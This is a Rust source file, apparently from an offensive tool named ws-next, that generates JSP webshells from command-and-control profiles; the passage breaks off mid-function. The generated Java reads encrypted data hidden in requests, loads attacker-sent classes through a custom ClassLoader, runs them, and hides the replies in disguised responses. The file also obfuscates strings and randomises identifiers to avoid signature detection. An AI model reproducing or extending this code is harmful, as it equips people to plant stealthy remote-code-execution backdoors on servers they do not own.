//! Self-developed C2 profile code generator for the ws-next Java runtime.
//!
//! Template model:
//! * each chain step contributes Java method snippets from
//!   `assets/runtime/java/steps/<step>.properties` (`encryptionMethod`,
//!   `decryptionMethod`, `encryptionCallMethod`, `decryptionCallMethod`);
//! * request-channel extraction code is generated from the profile's HTTP envelope
//!   (raw body / form / url / query / header / cookie, with channel appends);
//! * request decryption and response encryption call sequences are emitted in the
//!   exact order expected by the Rust client's `ProfileCodec`;
//! * response wrapping (body template, header, cookie, status code, appends) is
//!   generated from the profile's response configuration.
//!
//! The generated JSP only contains the channel/chain code plus a tiny WSN1 loader;
//! the runtime classes are sent by the client in the first request body (magic
//! `WSN1`), exactly like a classic dynamic payload.

use std::collections::HashSet;
use std::fs;
use std::path::PathBuf;

use ws_core::{Result, WsError};
use ws_traffic::{
    normalize_xor_key, C2Profile, C2ProfileContext, ChainStep, RequestCarrier, RequestCarrierKind,
    ResolvedChainKeys, ResponseChannelKind,
};

use crate::template::Vars;

pub(crate) const CHANNEL_TOKEN: &str = "@@@CHANNEL";
pub(crate) const DEFAULT_BIND_KEY: &str = "wsnext-bind-key!";

const STATIC_HOLDER_JAVA: &str = r#"private static volatile java.lang.reflect.Method _WSNEXT_H;
private static final class LoaderLock {}"#;

const LOADER_JAVA: &str = r#"static class L extends ClassLoader { L(ClassLoader p) { super(p); } Class d(String n, byte[] b) { return defineClass(n, b, 0, b.length); } }"#;

const ENTRY_JAVA: &str = r#"private static byte[] _ds(int[] a, int k) { byte[] b = new byte[a.length]; for (int i = 0; i < a.length; i++) { b[i] = (byte)((a[i] & 0xff) ^ k); } return b; }
private static byte[] _uz(byte[] b) throws Throwable {
if (b == null || b.length < 2 || b[0] != 0x1f || (b[1] & 0xff) != 0x8b) { return b; }
java.util.zip.GZIPInputStream g = new java.util.zip.GZIPInputStream(new java.io.ByteArrayInputStream(b));
java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream();
byte[] buf = new byte[8192];
int n;
while ((n = g.read(buf)) != -1) { if (n > 0) { o.write(buf, 0, n); } }
g.close();
return o.toByteArray();
}
private static byte[] _wn(byte[] d, ClassLoader p) throws Throwable {
if (d != null && d.length >= 8 && (d[0] & 0xff) == 0x__M0__ && (d[1] & 0xff) == 0x__M1__ && (d[2] & 0xff) == 0x__M2__ && (d[3] & 0xff) == 0x__M3__) {
java.io.DataInputStream in = new java.io.DataInputStream(new java.io.ByteArrayInputStream(d));
in.readInt();
int n = in.readInt();
synchronized (LoaderLock.class) {
L cl = _WSNEXT_H == null ? new L(p) : null;
for (int i = 0; i < n; i++) {
byte[] nb = new byte[in.readInt()];
in.readFully(nb);
byte[] cb = new byte[in.readInt()];
in.readFully(cb);
cb = _uz(cb);
if (cl != null) cl.d(null, cb);
}
if (cl != null) _WSNEXT_H = cl.loadClass(new String(_ds(new int[]{32,43,109,49,34,116,13,41,8,47,52,46,51,55,63}, 90))).getMethod("dispatch", byte[].class);
}
d = new byte[in.available()];
in.readFully(d);
}
if (_WSNEXT_H == null || d == null || d.length < 2) { return null; }
return (byte[]) _WSNEXT_H.invoke(null, d);
}"#;

const HELPER_BASE64_DECODE: &str = r#"public static byte[] base64Decode(byte[] data) { if (data == null) { return null; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); int acc = 0; int bits = 0; for (int i = 0; i < data.length; i++) { int c = data[i] & 0xff; if (c == '=') { break; } if (c == ' ' || c == '\r' || c == '\n' || c == '\t') { continue; } int v = tbl.indexOf((char) c); if (v < 0) { continue; } acc = (acc << 6) | v; bits += 6; if (bits >= 8) { bits -= 8; bos.write((acc >> bits) & 0xff); } } return bos.toByteArray(); }"#;

const HELPER_BASE64_ENCODE: &str = r#"public static byte[] base64Encode(byte[] data) { if (data == null) { return new byte[0]; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; byte[] out = new byte[((data.length + 2) / 3) * 4]; int o = 0; for (int i = 0; i < data.length; i += 3) { int b0 = data[i] & 0xff; int b1 = i + 1 < data.length ? data[i + 1] & 0xff : 0; int b2 = i + 2 < data.length ? data[i + 2] & 0xff : 0; out[o++] = (byte) tbl.charAt(b0 >> 2); out[o++] = (byte) tbl.charAt(((b0 & 0x03) << 4) | (b1 >> 4)); out[o++] = (byte) (i + 1 < data.length ? tbl.charAt(((b1 & 0x0f) << 2) | (b2 >> 6)) : '='); out[o++] = (byte) (i + 2 < data.length ? tbl.charAt(b2 & 0x3f) : '='); } return out; }"#;

const HELPER_UTF8: &str = r#"public static byte[] utf8(String s) { try { return s.getBytes("UTF-8"); } catch (Throwable e) { return s.getBytes(); } }"#;

const HELPER_PERCENT_DECODE: &str = r#"public static byte[] percentDecodeBytes(byte[] data) { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; if (b == '%' && i + 2 < data.length) { int hi = Character.digit((char) data[i + 1], 16); int lo = Character.digit((char) data[i + 2], 16); if (hi >= 0 && lo >= 0) { bos.write((hi << 4) | lo); i += 2; continue; } } bos.write(b); } return bos.toByteArray(); }"#;

const HELPER_PERCENT_ENCODE: &str = r#"public static String percentEncodeBytes(byte[] data) { StringBuilder sb = new StringBuilder(data.length * 2); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; boolean keep = (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '-' || b == '_' || b == '.' || b == '~'; if (keep) { sb.append((char) b); } else { sb.append('%'); String h = Integer.toHexString(b).toUpperCase(); if (h.length() < 2) { sb.append('0'); } sb.append(h); } } return sb.toString(); }"#;

const HELPER_READ_ALL: &str = r#"public static byte[] readAllBytes(java.io.InputStream in) throws java.io.IOException { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(); byte[] buf = new byte[4096]; int n; while ((n = in.read(buf)) != -1) { if (n > 0) { bos.write(buf, 0, n); } } return bos.toByteArray(); }"#;

const HELPER_INDEX_OF: &str = r#"public static int indexOfBytes(byte[] haystack, byte[] needle, int from) { if (needle.length == 0) { return from <= haystack.length ? from : -1; } for (int i = Math.max(0, from); i <= haystack.length - needle.length; i++) { boolean ok = true; for (int j = 0; j < needle.length; j++) { if (haystack[i + j] != needle[j]) { ok = false; break; } } if (ok) { return i; } } return -1; }"#;

const HELPER_STRIP_BETWEEN: &str = r#"public static byte[] stripBetween(byte[] data, byte[] prefix, byte[] suffix) { int start = 0; if (prefix.length > 0) { int p = indexOfBytes(data, prefix, 0); if (p < 0) { return data; } start = p + prefix.length; } int end = data.length; if (suffix.length > 0) { int p = indexOfBytes(data, suffix, start); if (p >= 0) { end = p; } } if (end < start) { return new byte[0]; } byte[] out = new byte[end - start]; System.arraycopy(data, start, out, 0, out.length); return out; }"#;

const HELPER_STRIP_APPENDS: &str = r#"public static byte[] stripAppends(byte[] data, int startLen, int endLen) { int total = startLen + endLen; if (total <= 0) { return data; } int n = data.length - total; if (n < 0) { return data; } byte[] out = new byte[n]; System.arraycopy(data, startLen, out, 0, n); return out; }"#;

const HELPER_JSON_ESCAPE: &str = r#"public static String jsonEscape(String s) { StringBuilder sb = new StringBuilder(s.length() + 16); for (int i = 0; i < s.length(); i++) { char c = s.charAt(i); switch (c) { case '"': sb.append("\\\""); break; case '\\': sb.append("\\\\"); break; case '\b': sb.append("\\b"); break; case '\f': sb.append("\\f"); break; case '\n': sb.append("\\n"); break; case '\r': sb.append("\\r"); break; case '\t': sb.append("\\t"); break; default: if (c < 0x20) { sb.append(String.format("\\u%04x", Integer.valueOf(c))); } else { sb.append(c); } } } return sb.toString(); }"#;

struct StepSnippet {
    encryption_method: String,
    decryption_method: String,
    encryption_call: String,
    decryption_call: String,
}

pub(crate) struct EnvelopeSpec {
    pub(crate) request_channel_start: Vec<u8>,
    pub(crate) request_channel_end: Vec<u8>,
    pub(crate) response_body: Vec<u8>,
    pub(crate) response_body_start: Vec<u8>,
    pub(crate) response_body_end: Vec<u8>,
    pub(crate) response_channel_start: Vec<u8>,
    pub(crate) response_channel_end: Vec<u8>,
    pub(crate) response_channel: ResponseChannelKind,
    pub(crate) response_headers: Vec<(String, String)>,
    pub(crate) response_cookies: Vec<(String, String)>,
    pub(crate) response_code: u16,
}

/// Java expression for a byte sequence always emitted as a numeric `new byte[]{...}`
/// literal (never as a readable string), used for signature-bearing values.
#[allow(dead_code)]
fn java_bytes_expr_raw(data: &[u8]) -> String {
    if data.is_empty() {
        return "new byte[0]".to_string();
    }
    let mut out = String::from("new byte[]{");
    for (i, b) in data.iter().enumerate() {
        if i > 0 {
            out.push(',');
        }
        out.push_str(&(*b as i8).to_string());
    }
    out.push('}');
    out
}

/// Java expression for a byte sequence without base64: a string literal for printable
/// ASCII, otherwise a `new byte[]{...}` literal.
fn java_bytes_expr(data: &[u8]) -> String {
    if data.is_empty() {
        return "new byte[0]".to_string();
    }
    if data.iter().all(|b| (0x20..=0x7e).contains(b)) {
        let text = std::str::from_utf8(data).expect("ascii is utf-8");
        format!("utf8(\"{}\")", jstr(text))
    } else {
        let mut out = String::from("new byte[]{");
        for (i, b) in data.iter().enumerate() {
            if i > 0 {
                out.push(',');
            }
            out.push_str(&(*b as i8).to_string());
        }
        out.push('}');
        out
    }
}

/// Escape text for inclusion inside a double-quoted Java string literal.
fn jstr(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for ch in s.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            _ => out.push(ch),
        }
    }
    out
}

pub(crate) fn find_sub(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

pub(crate) fn split_bytes_token(template: &[u8]) -> (Vec<u8>, Vec<u8>) {
    let token = CHANNEL_TOKEN.as_bytes();
    match find_sub(template, token) {
        Some(pos) => (
            template[..pos].to_vec(),
            template[pos + token.len()..].to_vec(),
        ),
        None => (Vec::new(), Vec::new()),
    }
}

pub(crate) fn split_str_token(template: &str) -> (String, String) {
    match template.find(CHANNEL_TOKEN) {
        Some(pos) => (
            template[..pos].to_string(),
            template[pos + CHANNEL_TOKEN.len()..].to_string(),
        ),
        None => (String::new(), String::new()),
    }
}

fn embedded_step(step: &str) -> Option<&'static str> {
    match step {
        "aes128" => Some(include_str!(
            "../../../assets/runtime/java/steps/aes128.properties"
        )),
        "aes256" => Some(include_str!(
            "../../../assets/runtime/java/steps/aes256.properties"
        )),
        "base64" => Some(include_str!(
            "../../../assets/runtime/java/steps/base64.properties"
        )),
        "datauri" => Some(include_str!(
            "../../../assets/runtime/java/steps/datauri.properties"
        )),
        "form" => Some(include_str!(
            "../../../assets/runtime/java/steps/form.properties"
        )),
        "gifdata" => Some(include_str!(
            "../../../assets/runtime/java/steps/gifdata.properties"
        )),
        "gzip" => Some(include_str!(
            "../../../assets/runtime/java/steps/gzip.properties"
        )),
        "hex" => Some(include_str!(
            "../../../assets/runtime/java/steps/hex.properties"
        )),
        "json" => Some(include_str!(
            "../../../assets/runtime/java/steps/json.properties"
        )),
        "pdfstream" => Some(include_str!(
            "../../../assets/runtime/java/steps/pdfstream.properties"
        )),
        "pngidat" => Some(include_str!(
            "../../../assets/runtime/java/steps/pngidat.properties"
        )),
        "rc4" => Some(include_str!(
            "../../../assets/runtime/java/steps/rc4.properties"
        )),
        "url" => Some(include_str!(
            "../../../assets/runtime/java/steps/url.properties"
        )),
        "xml" => Some(include_str!(
            "../../../assets/runtime/java/steps/xml.properties"
        )),
        "xor" => Some(include_str!(
            "../../../assets/runtime/java/steps/xor.properties"
        )),
        _ => None,
    }
}

fn load_step(step: &str) -> Result<StepSnippet> {
    let text = match embedded_step(step) {
        Some(text) => text.to_string(),
        None => {
            let path = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("../../assets/runtime/java/steps")
                .join(format!("{step}.properties"));
            fs::read_to_string(&path).map_err(|e| {
                WsError::Generator(format!("missing chain snippet {}: {e}", path.display()))
            })?
        }
    };
    let mut snip = StepSnippet {
        encryption_method: String::new(),
        decryption_method: String::new(),
        encryption_call: String::new(),
        decryption_call: String::new(),
    };
    for line in text.lines() {
        let line = line.trim_end_matches('\r');
        let Some((k, v)) = line.split_once('=') else {
            continue;
        };
        match k.trim() {
            "encryptionMethod" => snip.encryption_method = v.to_string(),
            "decryptionMethod" => snip.decryption_method = v.to_string(),
            "encryptionCallMethod" => snip.encryption_call = v.to_string(),
            "decryptionCallMethod" => snip.decryption_call = v.to_string(),
            _ => {}
        }
    }
    Ok(snip)
}

/// Java expression for the bind key. Literal strings containing a product signature
/// (`wsnext`) are built from a byte array so the plaintext never appears even without obfuscation.
fn java_bind_key_expr(bind_key: &str) -> String {
    if bind_key.to_ascii_lowercase().contains("wsnext") {
        let vals: Vec<String> = bind_key
            .as_bytes()
            .iter()
            .map(|b| ((*b) ^ 0x5a).to_string())
            .collect();
        return format!("new String(_ds(new int[]{{{}}}, 90))", vals.join(","));
    }
    format!("\"{}\"", jstr(bind_key))
}

fn fill_keys(code: &str, keys: &ResolvedChainKeys) -> String {
    code.replace("{xorKeyB}", &java_bytes_expr(&keys.xor_key))
        .replace("{rc4KeyB}", &java_bytes_expr(&keys.rc4_key))
        .replace("{aes128KeyB}", &java_bytes_expr(&keys.aes128_key))
        .replace("{aes256KeyB}", &java_bytes_expr(&keys.aes256_key))
        .replace("{aes256IVB}", &java_bytes_expr(&keys.aes256_iv))
        .replace("{bindKeyS}", &java_bind_key_expr(&keys.bind_key))
}

pub(crate) fn check_supported_steps(steps: &[ChainStep], context: &str) -> Result<()> {
    for step in steps {
        if matches!(step, ChainStep::PngPixels) {
            return Err(WsError::Generator(format!(
                "{context}: chain step 'pngpixels' is not supported by the Java profile generator (use pngidat/gifdata/pdfstream)"
            )));
        }
    }
    Ok(())
}

pub(crate) fn resolve_chain_input(spec: &str) -> Result<(Vec<ChainStep>, String)> {
    let trimmed = spec.trim();
    if trimmed.is_empty() {
        return Ok((vec![ChainStep::Raw], "raw".to_string()));
    }
    if let Some(resolved) = ws_traffic::codec_chain_spec(trimmed) {
        let steps = ws_traffic::parse_chain(resolved)?;
        return Ok((steps, resolved.to_string()));
    }
    let steps = ws_traffic::parse_chain(trimmed)?;
    Ok((steps, trimmed.to_string()))
}

fn build_global_code(
    req_steps: &[ChainStep],
    resp_steps: &[ChainStep],
    keys: &ResolvedChainKeys,
    runtime_key: &str,
    prelude: &str,
) -> Result<String> {
    let mut methods: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    for step in req_steps.iter().chain(resp_steps.iter()) {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        for part in [snip.encryption_method, snip.decryption_method] {
            let trimmed = part.trim();
            if trimmed.is_empty() {
                continue;
            }
            if seen.insert(trimmed.to_string()) {
                methods.push(fill_keys(trimmed, keys));
            }
        }
    }
    let body = format!("{prelude}\n{}", methods.join("\n"));
    let mut helpers: Vec<&str> = Vec::new();
    if body.contains("base64Decode(") {
        helpers.push(HELPER_BASE64_DECODE);
    }
    if body.contains("base64Encode(") {
        helpers.push(HELPER_BASE64_ENCODE);
    }
    if body.contains("percentDecodeBytes(") {
        helpers.push(HELPER_PERCENT_DECODE);
    }
    if body.contains("percentEncodeBytes(") {
        helpers.push(HELPER_PERCENT_ENCODE);
    }
    if body.contains("utf8(") {
        helpers.push(HELPER_UTF8);
    }
    if body.contains("readAllBytes(") {
        helpers.push(HELPER_READ_ALL);
    }
    if body.contains("stripBetween(") {
        helpers.push(HELPER_INDEX_OF);
        helpers.push(HELPER_STRIP_BETWEEN);
    }
    if body.contains("stripAppends(") {
        helpers.push(HELPER_STRIP_APPENDS);
    }
    if body.contains("jsonEscape(") {
        helpers.push(HELPER_JSON_ESCAPE);
    }

    let _ = runtime_key;
    let mut out = String::new();
    out.push_str(STATIC_HOLDER_JAVA);
    out.push('\n');
    out.push_str(LOADER_JAVA);
    out.push('\n');
    let magic = ws_traffic::payload_frame_magic(&keys.bind_key);
    let entry = ENTRY_JAVA
        .replace("__M0__", &format!("{:02x}", magic[0]))
        .replace("__M1__", &format!("{:02x}", magic[1]))
        .replace("__M2__", &format!("{:02x}", magic[2]))
        .replace("__M3__", &format!("{:02x}", magic[3]));
    out.push_str(&entry);
    out.push('\n');
    for helper in helpers {
        out.push_str(helper);
        out.push('\n');
    }
    for method in &methods {
        out.push_str(method);
        out.push('\n');
    }
    if out.contains("<%") || out.contains("%>") || out.contains("{{") {
        return Err(WsError::Generator(
            "generated Java code contains JSP/template delimiters".to_string(),
        ));
    }
    Ok(out)
}

fn apply_strip_appends(code: &mut String, start_len: usize, end_len: usize) {
    if start_len + end_len > 0 {
        code.push_str(&format!(
            "requestData = stripAppends(requestData, {}, {});\n",
            start_len, end_len
        ));
    }
}

fn apply_strip_between(code: &mut String, prefix: &[u8], suffix: &[u8]) {
    if prefix.is_empty() && suffix.is_empty() {
        return;
    }
    let p_expr = java_bytes_expr(prefix);
    let s_expr = java_bytes_expr(suffix);
    code.push_str(&format!(
        "requestData = stripBetween(requestData, {}, {});\n",
        p_expr, s_expr
    ));
}

fn build_request_channel(spec: &EnvelopeSpec, carrier: &RequestCarrier) -> Result<String> {
    let start_len = spec.request_channel_start.len();
    let end_len = spec.request_channel_end.len();
    let mut code = String::new();
    match carrier.kind {
        RequestCarrierKind::RawBody => {
            code.push_str("byte[] requestData = readAllBytes(request.getInputStream());\n");
            let template = if carrier.template.is_empty() {
                CHANNEL_TOKEN.as_bytes().to_vec()
            } else {
                carrier.template.as_bytes().to_vec()
            };
            let (pre, suf) = split_bytes_token(&template);
            apply_strip_between(&mut code, &pre, &suf);
            apply_strip_appends(&mut code, start_len, end_len);
        }
        RequestCarrierKind::FormParam | RequestCarrierKind::UrlParam => {
            code.push_str(&format!(
                "byte[] requestData = request.getParameter(\"{}\").getBytes(\"ISO-8859-1\");\n",
                jstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            apply_strip_between(&mut code, pre.as_bytes(), suf.as_bytes());
            apply_strip_appends(&mut code, start_len, end_len);
        }
        RequestCarrierKind::QueryRaw => {
            code.push_str(
                "byte[] requestData = percentDecodeBytes(request.getQueryString().getBytes(\"ISO-8859-1\"));\n",
            );
            let (pre, suf) = split_str_token(&carrier.template);
            apply_strip_between(&mut code, pre.as_bytes(), suf.as_bytes());
            apply_strip_appends(&mut code, start_len, end_len);
        }
        RequestCarrierKind::Header => {
            code.push_str(&format!(
                "byte[] requestData = percentDecodeBytes(request.getHeader(\"{}\").getBytes(\"ISO-8859-1\"));\n",
                jstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            apply_strip_between(&mut code, pre.as_bytes(), suf.as_bytes());
            apply_strip_appends(&mut code, start_len, end_len);
        }
        RequestCarrierKind::Cookie => {
            code.push_str("byte[] requestData = null;\n");
            code.push_str("javax.servlet.http.Cookie[] cookies = request.getCookies();\n");
            code.push_str("if (cookies != null) {\n");
            code.push_str("    for (int i = 0; i < cookies.length; i++) {\n");
            code.push_str(&format!(
                "        if (\"{}\".equals(cookies[i].getName())) {{\n",
                jstr(&carrier.name)
            ));
            code.push_str(
                "            requestData = percentDecodeBytes(cookies[i].getValue().getBytes(\"ISO-8859-1\"));\n",
            );
            code.push_str("            break;\n");
            code.push_str("        }\n");
            code.push_str("    }\n");
            code.push_str("}\n");
            let (pre, suf) = split_str_token(&carrier.template);
            apply_strip_between(&mut code, pre.as_bytes(), suf.as_bytes());
            apply_strip_appends(&mut code, start_len, end_len);
        }
    }
    Ok(code)
}

fn build_request_decryption_chain(steps: &[ChainStep], keys: &ResolvedChainKeys) -> Result<String> {
    let mut out = String::new();
    for step in steps.iter().rev() {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        if snip.decryption_call.trim().is_empty() {
            continue;
        }
        out.push_str(&fill_keys(snip.decryption_call.trim(), keys));
        out.push('\n');
    }
    Ok(out)
}

fn build_response_encryption_chain(
    steps: &[ChainStep],
    keys: &ResolvedChainKeys,
) -> Result<String> {
    let mut out = String::new();
    for step in steps {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        if snip.encryption_call.trim().is_empty() {
            continue;
        }
        out.push_str(&fill_keys(snip.encryption_call.trim(), keys));
        out.push('\n');
    }
    Ok(out)
}

fn append_channel_wrapper(channel: &mut String, spec: &EnvelopeSpec) {
    if spec.response_channel_start.is_empty() && spec.response_channel_end.is_empty() {
        return;
    }
    channel.push_str(
        "java.io.ByteArrayOutputStream _channelOut = new java.io.ByteArrayOutputStream();\n",
    );
    if !spec.response_channel_start.is_empty() {
        channel.push_str(&format!(
            "_channelOut.write({});\n",
            java_bytes_expr(&spec.response_channel_start)
        ));
    }
    channel.push_str("_channelOut.write(responseData);\n");
    if !spec.response_channel_end.is_empty() {
        channel.push_str(&format!(
            "_channelOut.write({});\n",
            java_bytes_expr(&spec.response_channel_end)
        ));
    }
    channel.push_str("responseData = _channelOut.toByteArray();\n");
}

fn build_response_channel(spec: &EnvelopeSpec) -> Result<String> {
    let token = CHANNEL_TOKEN.as_bytes();
    let mut code = String::new();

    let channel_header = match &spec.response_channel {
        ResponseChannelKind::Header(name) => Some(name.clone()),
        _ => None,
    };
    let channel_cookie = match &spec.response_channel {
        ResponseChannelKind::Cookie(name) => Some(name.clone()),
        _ => None,
    };

    for (k, v) in &spec.response_headers {
        if channel_header
            .as_deref()
            .is_some_and(|name| name.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
        {
            continue;
        }
        if k.eq_ignore_ascii_case("content-type") {
            code.push_str(&format!("response.setContentType(\"{}\");\n", jstr(v)));
            continue;
        }
        code.push_str(&format!(
            "response.setHeader(\"{}\", \"{}\");\n",
            jstr(k),
            jstr(v)
        ));
    }
    for (k, v) in &spec.response_cookies {
        if channel_cookie
            .as_deref()
            .is_some_and(|name| name.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
        {
            continue;
        }
        code.push_str(&format!(
            "response.addHeader(\"Set-Cookie\", \"{}={}; Path=/\");\n",
            jstr(k),
            jstr(v)
        ));
    }
    // 200 是默认状态码，不生成冗余 setStatus(200)
    if spec.response_code != 0 && spec.response_code != 200 {
        code.push_str(&format!("response.setStatus({});\n", spec.response_code));
    }

    match &spec.response_channel {
        ResponseChannelKind::Body => {
            let pos = find_sub(&spec.response_body, token).ok_or_else(|| {
                WsError::Generator(
                    "C2 profile responseBody must contain @@@CHANNEL for the body response channel"
                        .to_string(),
                )
            })?;
            let mut prefix = spec.response_body_start.clone();
            prefix.extend_from_slice(&spec.response_body[..pos]);
            let mut suffix = spec.response_body[pos + token.len()..].to_vec();
            suffix.extend_from_slice(&spec.response_body_end);
            if !prefix.is_empty() {
                code.push_str(&format!(
                    "response.getOutputStream().write({});\n",
                    java_bytes_expr(&prefix)
                ));
            }
            append_channel_wrapper(&mut code, spec);
            code.push_str("response.getOutputStream().write(responseData);\n");
            if !suffix.is_empty() {
                code.push_str(&format!(
                    "response.getOutputStream().write({});\n",
                    java_bytes_expr(&suffix)
                ));
            }
        }
        ResponseChannelKind::Header(name) => {
            append_channel_wrapper(&mut code, spec);
            code.push_str(&format!(
                "response.setHeader(\"{}\", new String(responseData, \"ISO-8859-1\"));\n",
                jstr(name)
            ));
            code.push_str("response.setContentLength(0);\n");
        }
        ResponseChannelKind::Cookie(name) => {
            append_channel_wrapper(&mut code, spec);
            code.push_str(&format!(
                "response.addHeader(\"Set-Cookie\", \"{}=\" + percentEncodeBytes(responseData) + \"; Path=/\");\n",
                jstr(name)
            ));
            code.push_str("response.setContentLength(0);\n");
        }
    }
    Ok(code)
}

fn bootstrap_code(_runtime_key: &str) -> String {
    "byte[] responseData = _wn(requestData, getClass().getClassLoader());
if (responseData == null) { return; }
"
    .to_string()
}

fn is_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

/// Replace whole-identifier occurrences of `from` with `to` (never inside longer identifiers).
fn replace_ident(code: &str, from: &str, to: &str) -> String {
    let bytes = code.as_bytes();
    let f = from.as_bytes();
    let mut out = String::with_capacity(code.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i..].starts_with(f) {
            let before_ok = i == 0 || !is_ident_char(bytes[i - 1]);
            let after = i + f.len();
            let after_ok = after >= bytes.len() || !is_ident_char(bytes[after]);
            if before_ok && after_ok {
                out.push_str(to);
                i = after;
                continue;
            }
        }
        let ch = code[i..].chars().next().expect("char boundary");
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Random Java identifier (Godzilla `TemplateEx` style: 4-8 chars, starts with a letter).
fn random_ident() -> String {
    use rand::Rng;
    const FIRST: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    const REST: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut rng = rand::thread_rng();
    let len = rng.gen_range(4..=8);
    let mut s = String::with_capacity(len);
    s.push(FIRST[rng.gen_range(0..FIRST.len())] as char);
    for _ in 1..len {
        s.push(REST[rng.gen_range(0..REST.len())] as char);
    }
    s
}

/// Rename the persistent loader identifiers (`_WSNEXT_H`, `LoaderLock`, `L`) to random
/// per-generation names so generated JSPs do not share a fixed fingerprint.
fn randomize_code(code: &str, renames: &[(&str, String)]) -> String {
    let mut out = code.to_string();
    for (from, to) in renames {
        out = replace_ident(&out, from, to);
    }
    out
}

fn assemble_vars(
    req_steps: &[ChainStep],
    resp_steps: &[ChainStep],
    keys: &ResolvedChainKeys,
    spec: &EnvelopeSpec,
    carrier: &RequestCarrier,
    runtime_key: &str,
) -> Result<Vars> {
    check_supported_steps(req_steps, "request chain")?;
    check_supported_steps(resp_steps, "response chain")?;
    let request_channel = build_request_channel(spec, carrier)?;
    let request_decryption_chain = build_request_decryption_chain(req_steps, keys)?;
    let response_encryption_chain = build_response_encryption_chain(resp_steps, keys)?;
    let response_channel = build_response_channel(spec)?;
    let bootstrap = bootstrap_code(runtime_key);
    let prelude = format!(
        "{request_channel}\n{request_decryption_chain}\n{bootstrap}\n{response_encryption_chain}\n{response_channel}"
    );
    let global_code = build_global_code(req_steps, resp_steps, keys, runtime_key, &prelude)?;

    let renames = [
        ("_WSNEXT_H", random_ident()),
        ("LoaderLock", random_ident()),
        ("L", random_ident()),
        ("_wn", random_ident()),
        ("_uz", random_ident()),
    ];
    let request_channel = randomize_code(&request_channel, &renames);
    let request_decryption_chain = randomize_code(&request_decryption_chain, &renames);
    let response_encryption_chain = randomize_code(&response_encryption_chain, &renames);
    let response_channel = randomize_code(&response_channel, &renames);
    let bootstrap = randomize_code(&bootstrap, &renames);
    let global_code = randomize_code(&global_code, &renames);

    let mut vars = Vars::new();
    vars.insert("globalCode", global_code);
    vars.insert("requestChannel", request_channel);
    vars.insert("requestDecryptionChain", request_decryption_chain);
    vars.insert("runtimeBootstrap", bootstrap);
    vars.insert("responseEncryptionChain", response_encryption_chain);
    vars.insert("responseChannel", response_channel);
    Ok(vars)
}

/// Resolved inputs shared by every language backend (Java JSP, C# ASPX/ASHX/ASMX/SOAP).
pub(crate) struct C2Inputs {
    pub(crate) req_steps: Vec<ChainStep>,
    pub(crate) resp_steps: Vec<ChainStep>,
    pub(crate) keys: ResolvedChainKeys,
    pub(crate) spec: EnvelopeSpec,
    pub(crate) carrier: RequestCarrier,
}

pub(crate) fn build_profile_inputs(
    profile: &C2Profile,
    user_key: &str,
    user_bind_key: &str,
) -> Result<C2Inputs> {
    let context = C2ProfileContext::new(std::sync::Arc::new(profile.clone()));
    let keys = context.resolve_keys(user_key, user_bind_key)?;
    let carrier = context.request_carrier()?;
    let req_steps = context.request_chain().to_vec();
    let resp_steps = context.response_chain().to_vec();
    let spec = EnvelopeSpec {
        request_channel_start: profile.request_channel_start.clone(),
        request_channel_end: profile.request_channel_end.clone(),
        response_body: profile.response_body.clone(),
        response_body_start: profile.response_body_start.clone(),
        response_body_end: profile.response_body_end.clone(),
        response_channel_start: profile.response_channel_start.clone(),
        response_channel_end: profile.response_channel_end.clone(),
        response_channel: profile.response_channel.clone(),
        response_headers: profile.response_headers.clone(),
        response_cookies: profile.response_cookies.clone(),
        response_code: profile.response_code,
    };
    Ok(C2Inputs {
        req_steps,
        resp_steps,
        keys,
        spec,
        carrier,
    })
}

pub(crate) fn build_simple_inputs(
    req_chain: &str,
    resp_chain: &str,
    key: &str,
    bind_key: &str,
) -> Result<C2Inputs> {
    let (req_steps, _) = resolve_chain_input(req_chain)?;
    let (resp_steps, _) = resolve_chain_input(resp_chain)?;
    let all: Vec<ChainStep> = req_steps.iter().chain(resp_steps.iter()).copied().collect();
    let uses = |pred: &dyn Fn(ChainStep) -> bool| all.iter().copied().any(pred);
    let uses_xor = uses(&|s| matches!(s, ChainStep::Xor | ChainStep::Rc4));
    let uses_aes128 = uses(&|s| matches!(s, ChainStep::Aes128));
    let uses_aes256 = uses(&|s| matches!(s, ChainStep::Aes256));
    let key_bytes = key.as_bytes().to_vec();
    if uses_xor && key_bytes.is_empty() {
        return Err(WsError::Generator(
            "xor/rc4 chain step requires a non-empty key".to_string(),
        ));
    }
    let (aes128_key, aes256_key, aes256_iv) = if key_bytes.is_empty() {
